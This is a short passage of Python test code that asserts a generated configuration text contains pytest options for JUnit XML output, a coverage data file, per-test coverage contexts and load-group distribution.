                   "--junit-xml=/out/junit.xml", "COVERAGE_FILE=/out/coverage.db",
                   "--cov-context=test", "--dist=loadgroup"):
        assert needed in text, needed
